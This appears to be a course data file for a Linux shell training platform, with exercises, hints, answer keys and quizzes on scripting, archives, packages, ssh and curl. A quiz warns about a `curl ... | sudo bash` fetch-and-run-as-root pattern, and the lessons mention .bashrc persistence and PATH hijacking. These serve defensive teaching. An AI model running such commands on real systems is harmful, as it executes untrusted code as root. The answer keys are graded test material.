it permanent",detail:"Add the line to the end of `~/.bashrc`, then load it with `source`.",type:"simulated_state",condition:"has(/home/learner/.bashrc, /alias logs=/) && sourced",see:{t:"Settings that stay",id:"s-settings-that-stay"},near:[{k:"cmd",re:"^alias logs",fl:"",html:"That works until you log out. To keep it, add the same line to <code>~/.bashrc</code>."},{k:"cmd",re:"[^>]>\\s*~?\\/?(home\\/learner\\/)?\\.bashrc",fl:"",html:"Careful, one arrow replaces the whole file. Use two: <code>&gt;&gt;</code>."},{k:"if",cond:"has(/home/learner/.bashrc, /alias logs=/)",html:"The line is in the file. Load it now with <code>source ~/.bashrc</code>."}],hints:["There are two steps: write the line into the file, then load the file.","The line is <code>alias logs=&#39;cd /var/log&#39;</code>. Add it with <code>echo</code> and two arrows, or open ~/.bashrc in nano.","<code>echo &quot;alias logs=&#39;cd /var/log&#39;&quot; &gt;&gt; ~/.bashrc</code>, then <code>source ~/.bashrc</code>, then try <code>logs</code>."],learnHtml:"An <strong>alias</strong> is a short name for a longer command: <code>alias ll=&#39;ls -la&#39;</code>. It is gone when you close the shell, unless it is written in <code>~/.bashrc</code>, which runs every time you open one.",answer:{cmds:[`echo "alias logs='cd /var/log'" >> ~/.bashrc`,"source ~/.bashrc"]},titleHtml:"Make an alias <code>logs</code> that goes to <code>/var/log</code>, and make it permanent",detailHtml:"Add the line to the end of <code>~/.bashrc</code>, then load it with <code>source</code>."},{id:"s1",title:"Write `hello.sh`. It should greet the name you give it, and you should be able to run it with `./hello.sh Mira`",detail:"First line `#!/bin/bash`. The first argument is `$1`. Do not forget `chmod +x`.",type:"simulated_state",condition:"has(/home/learner/hello.sh, /^#!\\/bin\\/(ba)?sh[\\s\\S]*\\$\\{?1/) && typed(/^\\.\\/hello\\.sh \\S+/)",see:{t:"A script",id:"s-a-script"},near:[{k:"cmd",re:"^\\.\\/hello\\.sh$",fl:"",html:"It runs, but you gave it no name. Try <code>./hello.sh Mira</code>."},{k:"cmd",re:"^hello\\.sh",fl:"",html:"Add <code>./</code> in front, so the shell looks in this folder."},{k:"if",cond:"has(/home/learner/hello.sh, /echo/) && !has(/home/learner/hello.sh, /\\$\\{?1/)",html:"The script does not use the name you give it yet. Put <code>$1</code> in the greeting."},{k:"if",cond:"has(/home/learner/hello.sh, /\\$\\{?1/) && !has(/home/learner/hello.sh, /^#!/)",html:"Add <code>#!/bin/bash</code> as the very first line."},{k:"if",cond:"has(/home/learner/hello.sh, /^#![\\s\\S]*\\$\\{?1/)",html:"The script looks good. Make it executable with <code>chmod +x hello.sh</code>, then run it with a name."}],hints:["The script needs only two lines. Write it with <code>nano hello.sh</code>, or in the Text Editor.","Line 1 is <code>#!/bin/bash</code>. Line 2 prints a greeting that contains <code>$1</code>, which is the first word after the script&#39;s name.","The file: <code>#!/bin/bash</code> and <code>echo &quot;Hello, $1&quot;</code>. Save it. Then <code>chmod +x hello.sh</code>, and <code>./hello.sh Mira</code>."],learnHtml:"A <strong>script</strong> is a text file with commands. The first line says which program should read it. Whatever you type after the script&#39;s name arrives as <code>$1</code>, <code>$2</code> and so on.",answer:{cmds:[`printf '#!/bin/bash\\necho "Hello, $1"\\n' > hello.sh`,"chmod +x hello.sh","./hello.sh Mira"]},titleHtml:"Write <code>hello.sh</code>. It should greet the name you give it, and you should be able to run it with <code>./hello.sh Mira</code>",detailHtml:"First line <code>#!/bin/bash</code>. The first argument is <code>$1</code>. Do not forget <code>chmod +x</code>."},{id:"s2",title:"Write `count.sh`. It should print how many reports in `reports` do not say `all quiet`",detail:"Use `$( )` and `grep -L` or a loop. Run it with `bash count.sh`.",type:"simulated_state",condition:"has(/home/learner/count.sh, /grep|for/) && typed(/^(bash |\\.\\/)count\\.sh/)",see:{t:"Repeating",id:"s-repeating"},near:[{k:"cmd",re:"^grep -L",fl:"",html:"That is the right idea. Now put the line in count.sh and run it with <code>bash count.sh</code>."},{k:"if",cond:"has(/home/learner/count.sh, /grep|for/)",html:"The script is written. Run it with <code>bash count.sh</code>."}],hints:["Find the answer on the command line first. Then put that line into the file.","<code>grep -L &#39;all quiet&#39; reports/*.txt</code> prints the names of reports without those words. Count them with a pipe.","Write <code>grep -L &#39;all quiet&#39; reports/*.txt | wc -l</code> into count.sh. Then <code>bash count.sh</code>. It prints 1."],learnHtml:"Anything you can type, a script can do. <code>grep -L</code> prints the names of files that do <strong>not</strong> contain a text, and you know how to count lines.",answer:{cmds:[`echo "grep -L 'all quiet' reports/*.txt | wc -l" > count.sh`,"bash count.sh"]},titleHtml:"Write <code>count.sh</code>. It should print how many reports in <code>reports</code> do not say <code>all quiet</code>",detailHtml:"Use <code>$( )</code> and <code>grep -L</code> or a loop. Run it with <code>bash count.sh</code>."},{id:"s3",title:"Write `check.sh`. It should ping every server in `servers.txt` once and print `up` or `down` for each",detail:"Read the file with a loop, then use `if ping -c 1 ...; then`.",type:"simulated_state",condition:"has(/home/learner/check.sh, /(for|while)[\\s\\S]*ping[\\s\\S]*(done)/) && has(/home/learner/check.sh, /if|&&/) && typed(/^(bash |\\.\\/)check\\.sh/)",see:{t:"Repeating",id:"s-repeating"},near:[{k:"if",cond:"has(/home/learner/check.sh, /ping/) && !has(/home/learner/check.sh, /for|while/)",html:"It pings, but only once. Put a loop around it, so that every server gets a turn."},{k:"if",cond:"has(/home/learner/check.sh, /ping[\\s\\S]*done/)",html:"The script is written. Run it with <code>bash check.sh</code>."},{k:"cmd",re:"^bash check\\.sh",fl:"",html:"It gave an error. Every <code>if</code> needs <code>then</code> and <code>fi</code>, and every <code>for</code> needs <code>do</code> and <code>done</code>."}],hints:["Start with a loop that only prints each server. When that works, add the ping.","The loop: <code>for s in $(cat servers.txt); do</code> ... <code>done</code>. Inside, an <code>if</code> with <code>ping -c 1 $s &gt; /dev/null</code>.","Six lines: <code>for s in $(cat servers.txt); do</code> / <code>if ping -c 1 $s &gt; /dev/null; then</code> / <code>echo &quot;$s up&quot;</code> / <code>else echo &quot;$s down&quot;</code> / <code>fi</code> / <code>done</code>. Then <code>bash check.sh</code>."],learnHtml:"A <strong>loop</strong> does the same thing for each item in a list. <code>if</code> chooses what happens next. A command that works counts as true, so you can write <code>if ping -c 1 &quot;$s&quot; &gt; /dev/null; then</code>.",answer:{cmds:[`printf 'for s in $(cat servers.txt); do\\nif ping -c 1 $s > /dev/null; then echo "$s up"; else echo "$s down"; fi\\ndone\\n' > check.sh`,"bash check.sh"]},titleHtml:"Write <code>check.sh</code>. It should ping every server in <code>servers.txt</code> once and print <code>up</code> or <code>down</code> for each",detailHtml:"Read the file with a loop, then use <code>if ping -c 1 ...; then</code>."},{id:"safe",title:"Run a script with `bash -x` to watch every step",type:"simulated_state",condition:"typed(/^bash -x /)",see:{t:"Good habits",id:"s-good-habits"},near:[{k:"cmd",re:"^\\.\\/\\w+\\.sh",fl:"",html:"Start it through bash this time: <code>bash -x hello.sh Mira</code>."}],hints:["You start the script through bash and add an option.","The option is <code>-x</code>. The lines with a plus sign show what is about to run.","<code>bash -x hello.sh Mira</code>"],learnHtml:"When a script does something odd, let it show its work. With <code>-x</code>, bash prints each line just before it runs.",answer:{cmds:["bash -x hello.sh Mira"]},titleHtml:"Run a script with <code>bash -x</code> to watch every step"},{id:"path",title:"Move `hello.sh` to `~/bin`, add that folder to `PATH`, and run `hello.sh` from anywhere",detail:'`export PATH="$HOME/bin:$PATH"`',type:"simulated_state",condition:"exists(/home/learner/bin/hello.sh) && path-changed && typed(/^hello\\.sh/)",see:{t:"Variables",id:"s-variables"},near:[{k:"cmd",re:"^(export )?PATH=(?!.*\\$PATH)",fl:"",html:"The old list is gone, so most commands are missing now. Repair it with <code>export PATH=&quot;$HOME/bin:/usr/local/bin:/usr/bin:/bin&quot;</code>."},{k:"if",cond:"exists(/home/learner/bin/hello.sh) && !path-changed",html:"It is in the right folder. Now add that folder to PATH."},{k:"if",cond:"path-changed && !exists(/home/learner/bin/hello.sh)",html:"PATH is ready. Now move the script: <code>mkdir -p bin</code>, then <code>mv hello.sh bin/</code>."}],hints:["Three steps: make the folder, move the script, tell the shell about the folder.","PATH is a list with colons. Put your folder in front and keep the rest: <code>&quot;$HOME/bin:$PATH&quot;</code>.","<code>mkdir -p bin</code>, <code>mv hello.sh bin/</code>, <code>export PATH=&quot;$HOME/bin:$PATH&quot;</code>, then <code>hello.sh Mira</code> without the <code>./</code>."],learnHtml:"You had to type <code>./</code> because your folder is not in <code>PATH</code>. Add your own <code>bin</code> folder and your scripts work like any other command. Keep the old list, or <code>ls</code> will stop working.",answer:{cmds:["mkdir -p bin","mv hello.sh bin/",'export PATH="$HOME/bin:$PATH"',"hello.sh Mira"]},titleHtml:"Move <code>hello.sh</code> to <code>~/bin</code>, add that folder to <code>PATH</code>, and run <code>hello.sh</code> from anywhere",detailHtml:"<code>export PATH=&quot;$HOME/bin:$PATH&quot;</code>"}],flags:[],quiz:[{id:"q1",prompt:"What does `NAME = Mira` do in bash?",options:["Prints Mira","Compares two values","Sets the variable","Fails, because bash looks for a program called NAME"],correct:3,explanation:"No spaces around the equals sign.",promptHtml:"What does <code>NAME = Mira</code> do in bash?",optionsHtml:["Prints Mira","Compares two values","Sets the variable","Fails, because bash looks for a program called NAME"],explHtml:"No spaces around the equals sign."},{id:"q2",prompt:'Why write `"$file"` with quotes in a script?',options:["It looks better","Names with spaces stay in one piece","Quotes are required","It is faster"],correct:1,explanation:"Without quotes, `my file.txt` becomes two arguments.",promptHtml:"Why write <code>&quot;$file&quot;</code> with quotes in a script?",optionsHtml:["It looks better","Names with spaces stay in one piece","Quotes are required","It is faster"],explHtml:"Without quotes, <code>my file.txt</code> becomes two arguments."},{id:"q3",prompt:"An attacker can write to a folder that is first in your PATH. So what?",options:["Your password changes","Your PATH becomes longer","Nothing","They can put a fake `ls` there and you will run it"],correct:3,explanation:"The shell runs the first match it finds. That is also why the current folder is not in PATH.",promptHtml:"An attacker can write to a folder that is first in your PATH. So what?",optionsHtml:["Your password changes","Your PATH becomes longer","Nothing","They can put a fake <code>ls</code> there and you will run it"],explHtml:"The shell runs the first match it finds. That is also why the current folder is not in PATH."},{id:"q4",prompt:"What is `$?` right after a command that worked?",options:["0","1","empty","true"],correct:0,explanation:"Zero means success. Everything else is some kind of failure.",promptHtml:"What is <code>$?</code> right after a command that worked?",optionsHtml:["0","1","empty","true"],explHtml:"Zero means success. Everything else is some kind of failure."}],groups:[{title:"Variables",checks:["var","env","exp","code"]},{title:"Make it yours",checks:["al"]},{title:"Write programs",checks:["s1","s2","s3"]},{title:"Use them well",checks:["safe","path"]}],walk:`<ol>
<li><code>PORT=8443</code>, then <code>echo $PORT</code></li>
<li><code>env</code>: the variable is PATH.</li>
<li><code>export PORT</code></li>
<li><code>ls /nope</code>, then <code>echo $?</code>: 2</li>
<li><code>echo &quot;alias logs=&#39;cd /var/log&#39;&quot; &gt;&gt; ~/.bashrc</code>, then <code>source ~/.bashrc</code></li>
<li><code>nano hello.sh</code>, two lines: <code>#!/bin/bash</code> and <code>echo &quot;Hello, $1&quot;</code>. Then <code>chmod +x hello.sh</code> and <code>./hello.sh Mira</code></li>
<li><code>nano count.sh</code> with the line <code>grep -L &#39;all quiet&#39; reports/*.txt | wc -l</code>. Then <code>bash count.sh</code></li>
<li><code>nano check.sh</code> with a <code>for</code> loop over <code>$(cat servers.txt)</code> and an <code>if ping -c 1</code>. Then <code>bash check.sh</code></li>
<li><code>bash -x hello.sh Mira</code></li>
<li><code>mkdir bin</code>, <code>mv hello.sh bin/</code>, <code>export PATH=&quot;$HOME/bin:$PATH&quot;</code>, <code>hello.sh Mira</code></li>
</ol>
`,lessonHtml:`<h2 id="s-what-you-ll-learn">What you&#39;ll learn</h2>
<ul>
<li>How the shell stores and passes on values</li>
<li>How to keep your own settings</li>
<li>How to turn commands you repeat into a program</li>
</ul>
<h2 id="s-variables">Variables</h2>
<div class="md-t"><table>
<thead>
<tr>
<th>Write</th>
<th>Does</th>
</tr>
</thead>
<tbody><tr>
<td><code>NAME=Mira</code></td>
<td>Set. No spaces</td>
</tr>
<tr>
<td><code>echo &quot;$NAME&quot;</code></td>
<td>Read</td>
</tr>
<tr>
<td><code>export NAME</code></td>
<td>Pass it on to programs you start</td>
</tr>
<tr>
<td><code>unset NAME</code></td>
<td>Remove</td>
</tr>
<tr>
<td><code>env</code>, <code>printenv</code></td>
<td>List what is exported</td>
</tr>
<tr>
<td><code>read NAME</code></td>
<td>Ask the user</td>
</tr>
<tr>
<td><code>$(( 2 + 3 ))</code></td>
<td>Calculate</td>
</tr>
<tr>
<td><code>printf &quot;%s\\n&quot; &quot;$NAME&quot;</code></td>
<td>Print with exact formatting</td>
</tr>
</tbody></table></div>
<p>Important ones: <code>HOME</code>, <code>USER</code>, <code>PATH</code>, <code>PWD</code>, <code>SHELL</code>, <code>PS1</code> (your prompt).</p>
<p><strong>Quotes matter.</strong> <code>&quot;$NAME&quot;</code> puts the value in. <code>&#39;$NAME&#39;</code> prints the letters exactly as written.</p>
<h2 id="s-settings-that-stay">Settings that stay</h2>
<p><code>~/.bashrc</code> runs every time you open a shell. Put aliases, variables and <code>PATH</code> changes there, then run <code>source ~/.bashrc</code> to load it now. Attackers know this file too: a line hidden in it runs every time you log in.</p>
<p>An <strong>alias</strong> is a short name: <code>alias ll=&#39;ls -la&#39;</code>. <code>type ll</code> shows what a name really is, and <code>unalias ll</code> removes it.</p>
<h2 id="s-a-script">A script</h2>
<pre><code class="language-bash">#!/bin/bash
# greet somebody
if [ -z &quot;$1&quot; ]; then
    echo &quot;Who?&quot;
    exit 1
fi
echo &quot;Hello, $1&quot;
</code></pre>
<p>The first line, the <strong>shebang</strong>, says which program should read the rest. <code>chmod +x</code> makes it runnable, and <code>./</code> tells the shell to look in this folder.</p>
<div class="md-t"><table>
<thead>
<tr>
<th>Inside a script</th>
<th>Is</th>
</tr>
</thead>
<tbody><tr>
<td><code>$1</code>, <code>$2</code></td>
<td>Arguments</td>
</tr>
<tr>
<td><code>$#</code></td>
<td>How many</td>
</tr>
<tr>
<td><code>&quot;$@&quot;</code></td>
<td>All of them</td>
</tr>
<tr>
<td><code>$0</code></td>
<td>The script&#39;s own name</td>
</tr>
<tr>
<td><code>$?</code></td>
<td>Exit code of the last command</td>
</tr>
</tbody></table></div>
<h2 id="s-deciding">Deciding</h2>
<div class="md-t"><table>
<thead>
<tr>
<th>Test</th>
<th>True when</th>
</tr>
</thead>
<tbody><tr>
<td><code>[ -f a ]</code>, <code>[ -d a ]</code></td>
<td>It is a file, a folder</td>
</tr>
<tr>
<td><code>[ -z &quot;$a&quot; ]</code></td>
<td>It is empty</td>
</tr>
<tr>
<td><code>[ &quot;$a&quot; = &quot;$b&quot; ]</code></td>
<td>Texts are equal</td>
</tr>
<tr>
<td><code>[ &quot;$a&quot; -gt 5 ]</code></td>
<td>Number is greater. Also <code>-lt</code>, <code>-eq</code>, <code>-ne</code></td>
</tr>
<tr>
<td><code>if command; then</code></td>
<td>The command worked</td>
</tr>
</tbody></table></div>
<p><code>[ ... ]</code> is a command too. Its other name is <code>test</code>, and <code>man test</code> lists every check.</p>
<h2 id="s-repeating">Repeating</h2>
<pre><code class="language-bash">for f in reports/*.txt; do
    echo &quot;$f has $(wc -l &lt; &quot;$f&quot;) lines&quot;
done

while read -r name; do
    echo &quot;server: $name&quot;
done &lt; servers.txt

for i in $(seq 1 5); do echo &quot;try $i&quot;; done
</code></pre>
<h2 id="s-good-habits">Good habits</h2>
<ul>
<li><code>bash -x script.sh</code> prints every step.</li>
<li><code>set -e</code> at the top stops at the first error.</li>
<li>Quote every variable.</li>
<li>Never put a password in a script.</li>
</ul>
<h2 id="s-further-reading">Further reading</h2>
<ul>
<li><a href="https://www.shellcheck.net/" target="_blank" rel="noopener noreferrer">ShellCheck, finds mistakes in scripts</a></li>
<li><a href="https://attack.mitre.org/techniques/T1546/004/" target="_blank" rel="noopener noreferrer">MITRE ATT&amp;CK T1546.004: Unix Shell Configuration Modification</a></li>
</ul>
`,module:"02-linux-101",rabbits:[{id:"steam",title:"The scariest line of code",story:'In 2015 a script in Steam for Linux deleted a folder whose name was in a variable. When the variable was empty, the command became: delete everything. The programmer had even written "Scary!" above that line.',clue:"Tell `rm` to delete whatever a variable says.",when:"tried(/\\brm\\b.*\\$\\{?\\w/)",link:["What went wrong","https://www.pcworld.com/article/2871653/scary-steam-for-linux-bug-erases-all-the-personal-files-on-your-pc.html"],clueHtml:"Tell <code>rm</code> to delete whatever a variable says."},{id:"fizz",title:"Fizz, buzz, hired",story:"Count to 100, but say Fizz for multiples of 3 and Buzz for multiples of 5. This children's game became the most famous question in job interviews for programmers. You know enough now to write it.",clue:"Make a script named after a bubbly game for children.",when:"tried(/fizz/i)",link:["Fizz buzz","https://en.wikipedia.org/wiki/Fizz_buzz"],clueHtml:"Make a script named after a bubbly game for children."}]},{schema_version:1,id:"12-archives-packages-network",title:"Archives, packages and the network",summary:"Pack and unpack anything, install software safely, and move data between machines.",track:"core",difficulty:"intermediate",estimated_minutes:30,tags:["linux","tar","apt","ssh","curl"],objectives:["Create and open archives","Install and inspect packages","Check the network, fetch files and use ssh"],standards:{mitre_attack:["T1560.001","T1105","T1021.004","T1016","T1049"]},lesson:"lesson.md",desktop:{machine:"linux",apps:["terminal","files","guide"],open:["terminal"],world:{missing:["htop","jq","nmap"]},files:[{path:"/home/learner/project/README.md",content:`# berth display
`},{path:"/home/learner/project/app.py",content:`print('berth 4: clear')
`},{path:"/home/learner/project/data/tides.csv",content:`time,metres
04:12,1.1
10:31,4.6
16:40,1.0
22:58,4.4
`}]},checks:[{id:"tar",title:"Pack the folder `project` into `project.tar.gz`",detail:"`tar -czf archive folder`. Create, zip, file.",type:"simulated_state",condition:"exists(/home/learner/project.tar.gz) && typed(/^tar /)",see:{t:"Archives",id:"s-archives"},near:[{k:"cmd",re:"^tar -?czf project project",fl:"",html:"The name of the archive comes first: <code>project.tar.gz</code>, then the folder."},{k:"cmd",re:"^tar -?cz project",fl:"",html:"The <code>f</code> is missing. It says that a file name follows."},{k:"prog",name:"tar"}],hints:["Three letters: create, zip, file.","First the letters, then the name of the archive, then the folder. The archive ends in .tar.gz.","<code>tar -czf project.tar.gz project</code>"],learnHtml:"<code>tar</code> puts a whole folder into one file, and gzip makes it smaller. The letters are a sentence: <strong>c</strong>reate, <strong>z</strong>ip, <strong>f</strong>ile. Write the archive first and the folder after it.",answer:{cmds:["tar -czf project.tar.gz project"]},titleHtml:"Pack the folder <code>project</code> into <code>project.tar.gz</code>",detailHtml:"<code>tar -czf archive folder</code>. Create, zip, file."},{id:"list",title:"List what is inside without unpacking it",type:"simulated_state",condition:"typed(/^tar -?\\w*t\\w* /) || typed(/^tar --list/)",see:{t:"Archives",id:"s-archives"},near:[{k:"cmd",re:"^tar -?x",fl:"",html:"That unpacks it. To only look, use <code>t</code> instead of <code>x</code>."}],hints:["Only one letter changes. &quot;t&quot; is for table of contents.","Replace the c with a t. You do not need the folder this time.","<code>tar -tzf project.tar.gz</code>"],learnHtml:"Change the <strong>c</strong> to <strong>t</strong> and tar shows the table of contents. Nothing gets written, so it is safe with an archive from a stranger.",answer:{cmds:["tar -tzf project.tar.gz"]},titleHtml:"List what is inside without unpacking it"},{id:"untar",title:"Unpack it into a new folder called `restored`",detail:"The folder must exist first.",type:"simulated_state",condition:"exists(/home/learner/restored/project/data/tides.csv)",see:{t:"Archives",id:"s-archives"},near:[{k:"cmd",re:"^tar -?\\w*x(?!.*-C)",fl:"",html:"It unpacked right here. Add <code>-C restored</code> to choose the folder."},{k:"cmd",re:"-C restored",fl:"",html:"Does the folder exist? Make it first with <code>mkdir restored</code>."}],hints:["Make the folder first.","Now the letter is x, for extract. <code>-C</code> with a capital C says where to unpack.","<code>mkdir restored</code>, then <code>tar -xzf project.tar.gz -C restored</code>"],learnHtml:"<strong>x</strong> extracts. It unpacks into the folder you are in, unless you add <code>-C</code> and another folder.",answer:{cmds:["mkdir restored","tar -xzf project.tar.gz -C restored"]},titleHtml:"Unpack it into a new folder called <code>restored</code>",detailHtml:"The folder must exist first."},{id:"gz",title:"Compress a copy of `notes.txt` with `gzip`, and read it with `zcat` without unpacking",type:"simulated_state",condition:"typed(/^(zcat|gunzip -c|gzip -\\w*c\\w*d?) /) && ran(gzip)",see:{t:"Archives",id:"s-archives"},near:[{k:"cmd",re:"^gzip ",fl:"",html:"Packed. Now read it without unpacking: <code>zcat</code> and the name ending in .gz."},{k:"cmd",re:"^cat .*\\.gz",fl:"",html:"Those are the packed bytes. Use <code>zcat</code>."}],hints:["<code>gzip</code> replaces the file, so work on a copy: <code>cp notes.txt n.txt</code>.","After <code>gzip n.txt</code> you have n.txt.gz. There is a <code>cat</code> for zipped files.","<code>cp notes.txt n.txt</code>, <code>gzip n.txt</code>, <code>zcat n.txt.gz</code>"],learnHtml:"<code>gzip</code> works on one file and replaces it with a smaller one that ends in .gz. Old logs are often stored like this. <code>zcat</code> reads them directly.",answer:{cmds:["cp notes.txt n.txt","gzip n.txt","zcat n.txt.gz"]},titleHtml:"Compress a copy of <code>notes.txt</code> with <code>gzip</code>, and read it with <code>zcat</code> without unpacking"},{id:"apt",title:"Update the package list and install `htop`",detail:"Changing the system needs `sudo`. The password is shellschool.",type:"simulated_state",condition:"exists(/usr/bin/htop) && typed(/apt(-get)? update/)",see:{t:"Packages",id:"s-packages"},near:[{k:"cmd",re:"^apt(-get)? ",fl:"",html:"Only root may change the system. Put <code>sudo</code> in front."},{k:"cmd",re:"^sudo apt(-get)? install",fl:"",html:"Installed. Now also run <code>sudo apt update</code>. Normally that comes first, so you get the newest version."},{k:"cmd",re:"^sudo apt(-get)? update",fl:"",html:"The list is fresh. Now install it: <code>sudo apt install htop</code>."}],hints:["Refresh the list first, then install. Both need <code>sudo</code>.","<code>sudo apt update</code>, and then <code>sudo apt install</code> and the name. Answer the question with y.","<code>sudo apt update</code>, <code>sudo apt install htop</code>, then <code>y</code>. The password is <code>shellschool</code>."],learnHtml:"On Ubuntu, software comes from a trusted, signed collection. <code>apt update</code> fetches the list of what is available, and <code>apt install</code> gets a package. Both change the system, so they need <code>sudo</code>.",answer:{cmds:["sudo apt update","sudo apt install -y htop"]},titleHtml:"Update the package list and install <code>htop</code>",detailHtml:"Changing the system needs <code>sudo</code>. The password is shellschool."},{id:"ip",title:"What is this computer's address on `eth0`?",detail:"`ip a`",type:"answer_submitted",prompt:"IP address",accept:["10.20.4.17","10.20.4.17/24"],see:{t:"Looking at the network",id:"s-looking-at-the-network"},near:[{k:"ans",v:"127.0.0.1",html:"That is the loop back to itself. Look under eth0."},{k:"ans",v:"10.20.4.255",html:"That is the broadcast address. Yours comes right after <code>inet</code>."}],hints:["Type <code>ip a</code>. Ignore the part about <code>lo</code>.","Under <code>eth0</code>, find the line that begins with <code>inet</code>. The part after the slash is the size of the network.","It is <strong>10.20.4.17</strong>."],learnHtml:"A computer can have several network cards. <code>lo</code> is a loop back to itself, and <code>eth0</code> is the real one. The address is on the line that starts with <code>inet</code>.",answer:{v:"10.20.4.17"},titleHtml:"What is this computer&#39;s address on <code>eth0</code>?",detailHtml:"<code>ip a</code>"},{id:"ss",title:"One service listens only on this computer itself, not on the network. Which port?",detail:"`ss -tlnp`. The address 127.0.0.1 can only be reached from inside.",type:"answer_submitted",prompt:"Port",accept:["8712"],see:{t:"Looking at the network",id:"s-looking-at-the-network"},near:[{k:"ans",v:"53",html:"That one uses UDP and belongs to name lookup. Look at the TCP list: <code>ss -tln</code>."},{k:"ans",v:"80",html:"Everybody can reach that one, because it listens on 0.0.0.0."},{k:"ans",v:"22",html:"Everybody can reach that one, because it listens on 0.0.0.0."}],hints:["List the services that wait for connections: <code>ss -tln</code>.","Look at the column Local Address. Most say 0.0.0.0. One says 127.0.0.1.","It is port <strong>8712</strong>. Nobody outside this computer can reach it, and that is a good thing."],learnHtml:"A <strong>port</strong> is a numbered door, and a service waits behind it. <code>ss -tln</code> lists the open ones. <code>0.0.0.0</code> means anybody may knock, and <code>127.0.0.1</code> means only this computer.",answer:{v:"8712"},titleHtml:"One service listens only on this computer itself, not on the network. Which port?",detailHtml:"<code>ss -tlnp</code>. The address 127.0.0.1 can only be reached from inside."},{id:"dns",title:"Which address does `web01.harbourline.lab` have?",detail:"`dig +short`, `host` or `nslookup`",type:"answer_submitted",prompt:"IP address",accept:["10.20.4.20"],see:{t:"Looking at the network",id:"s-looking-at-the-network"},near:[],hints:["You need a command that asks DNS.","<code>dig +short</code> and the name prints just the address.","<code>dig +short web01.harbourline.lab</code> prints <strong>10.20.4.20</strong>."],learnHtml:"<strong>DNS</strong> is the phone book of the network: it turns names into addresses. <code>dig +short name</code> prints only the answer.",answer:{v:"10.20.4.20"},titleHtml:"Which address does <code>web01.harbourline.lab</code> have?",detailHtml:"<code>dig +short</code>, <code>host</code> or <code>nslookup</code>"},{id:"curl",title:"Ask the API for its status. Which depot is degraded?",detail:"`curl http://api.harbourline.lab/v2/status`",type:"answer_submitted",prompt:"Depot",accept:["east"],see:{t:"Moving data",id:"s-moving-data"},near:[{k:"cmd",re:"^curl (?!http)",fl:"",html:"Include <code>http://</code> in front."},{k:"ans",v:"north",html:"That one is up. Which one is not?"}],hints:["Fetch the address and read what comes back.","<code>curl http://api.harbourline.lab/v2/status</code>. In the answer, look for the part called &quot;depots&quot;.","north is up, south is up, and <strong>east</strong> is degraded."],learnHtml:"<code>curl</code> fetches a web address and prints what comes back. An <strong>API</strong> answers in a format for programs, usually JSON: names and values in braces.",answer:{v:"east"},titleHtml:"Ask the API for its status. Which depot is degraded?",detailHtml:"<code>curl http://api.harbourline.lab/v2/status</code>"},{id:"wget",title:"Download `http://intranet.harbourline.lab/tools/checklist.txt`",detail:"`wget`, or `curl -O`",type:"simulated_state",condition:"exists(/home/learner/checklist.txt)",see:{t:"Moving data",id:"s-moving-data"},near:[{k:"cmd",re:"^curl (?!.*-\\w*[oO]).*checklist",fl:"",html:"That prints it on the screen. Add <code>-O</code> to save it, or use <code>wget</code>."}],hints:["You want a file, not text on the screen.","<code>wget</code> and the full address. The file lands in the folder you are in.","<code>wget http://intranet.harbourline.lab/tools/checklist.txt</code>, then <code>cat checklist.txt</code>"],learnHtml:"<code>wget</code> saves what it downloads as a file, with the same name as on the server. Read a download before you use it, especially a script.",answer:{cmds:["wget http://intranet.harbourline.lab/tools/checklist.txt"]},titleHtml:"Download <code>http://intranet.harbourline.lab/tools/checklist.txt</code>",detailHtml:"<code>wget</code>, or <code>curl -O</code>"},{id:"ssh",title:"Log in to `backup01` with ssh, look at `/backups`, and come back",detail:"`ssh learner@backup01`. Say yes to the fingerprint. The password is shellschool.",type:"simulated_state",condition:"ssh && left",see:{t:"Moving data",id:"s-moving-data"},near:[{k:"if",cond:"ssh && !left",html:"You are on backup01 now. Look around with <code>ls /backups</code>, then type <code>exit</code>."}],hints:["<code>ssh</code>, then who you want to be, an @, and the name of the computer.","<code>ssh learner@backup01</code>. Type <code>yes</code> for the fingerprint. The password is <code>shellschool</code>, and you do not see it while typing.","When the prompt says backup01, type <code>ls /backups</code>, then <code>exit</code>."],learnHtml:"<code>ssh</code> opens a shell on another computer, and everything in between is encrypted. The first time, it shows the server&#39;s fingerprint and asks you to confirm. Watch the prompt: the name changes.",answer:{cmds:["ssh learner@backup01","ls /backups","exit"]},titleHtml:"Log in to <code>backup01</code> with ssh, look at <code>/backups</code>, and come back",detailHtml:"<code>ssh learner@backup01</code>. Say yes to the fingerprint. The password is shellschool."},{id:"scp",title:"Copy `project.tar.gz` to your home on `backup01`",detail:"`scp file user@host:` and do not forget the colon.",type:"simulated_state",condition:"scp-up",see:{t:"Moving data",id:"s-moving-data"},near:[{k:"cmd",re:"^scp [^:]*$",fl:"",html:"Without a colon it makes a copy on this computer, with a strange name. Remove that file, and add <code>:</code> at the end."}],hints:["It works like <code>cp</code>, but the target is on another computer.","The target is written as <code>user@computer:</code>. The colon at the end is important.","<code>scp project.tar.gz learner@backup01:</code>"],learnHtml:"<code>scp</code> copies files over ssh. The colon after the computer&#39;s name is what makes it another computer. Nothing after the colon means your home there.",answer:{cmds:["scp project.tar.gz learner@backup01:"]},titleHtml:"Copy <code>project.tar.gz</code> to your home on <code>backup01</code>",detailHtml:"<code>scp file user@host:</code> and do not forget the colon."}],flags:[],quiz:[{id:"q1",prompt:"What do the letters in `tar -xzf` mean?",options:["Exclude, zip, folder","Execute, zero, force","Extract, gzip, file","Nothing"],correct:2,explanation:"`c` creates, `t` lists and `x` extracts.",promptHtml:"What do the letters in <code>tar -xzf</code> mean?",optionsHtml:["Exclude, zip, folder","Execute, zero, force","Extract, gzip, file","Nothing"],explHtml:"<code>c</code> creates, <code>t</code> lists and <code>x</code> extracts."},{id:"q2",prompt:"The first time you ssh to a server it shows a fingerprint. Why?",options:["So you can check that you are talking to the right server","It is your password","To slow you down","It is decoration"],correct:0,explanation:"If the fingerprint changes later ssh warns you. Someone could be in the middle.",promptHtml:"The first time you ssh to a server it shows a fingerprint. Why?",optionsHtml:["So you can check that you are talking to the right server","It is your password","To slow you down","It is decoration"],explHtml:"If the fingerprint changes later ssh warns you. Someone could be in the middle."},{id:"q3",prompt:"A website tells you to run `curl https://... | sudo bash`. What is the risk?",options:["You run unknown code as root without reading it","None","It only works once","It uses a lot of data"],correct:0,explanation:"Download it, read it, then decide.",promptHtml:"A website tells you to run <code>curl https://... | sudo bash</code>. What is the risk?",optionsHtml:["You run unknown code as root without reading it","None","It only works once","It uses a lot of data"],explHtml:"Download it, read it, then decide."},{id:"q4",prompt:"A service listens on 0.0.0.0. What does that mean?",options:["It is off","It accepts connections on every network address of the computer","Only local programs can reach it","It has no address"],correct:1,explanation:"If only this computer needs it then bind it to 127.0.0.1.",promptHtml:"A service listens on 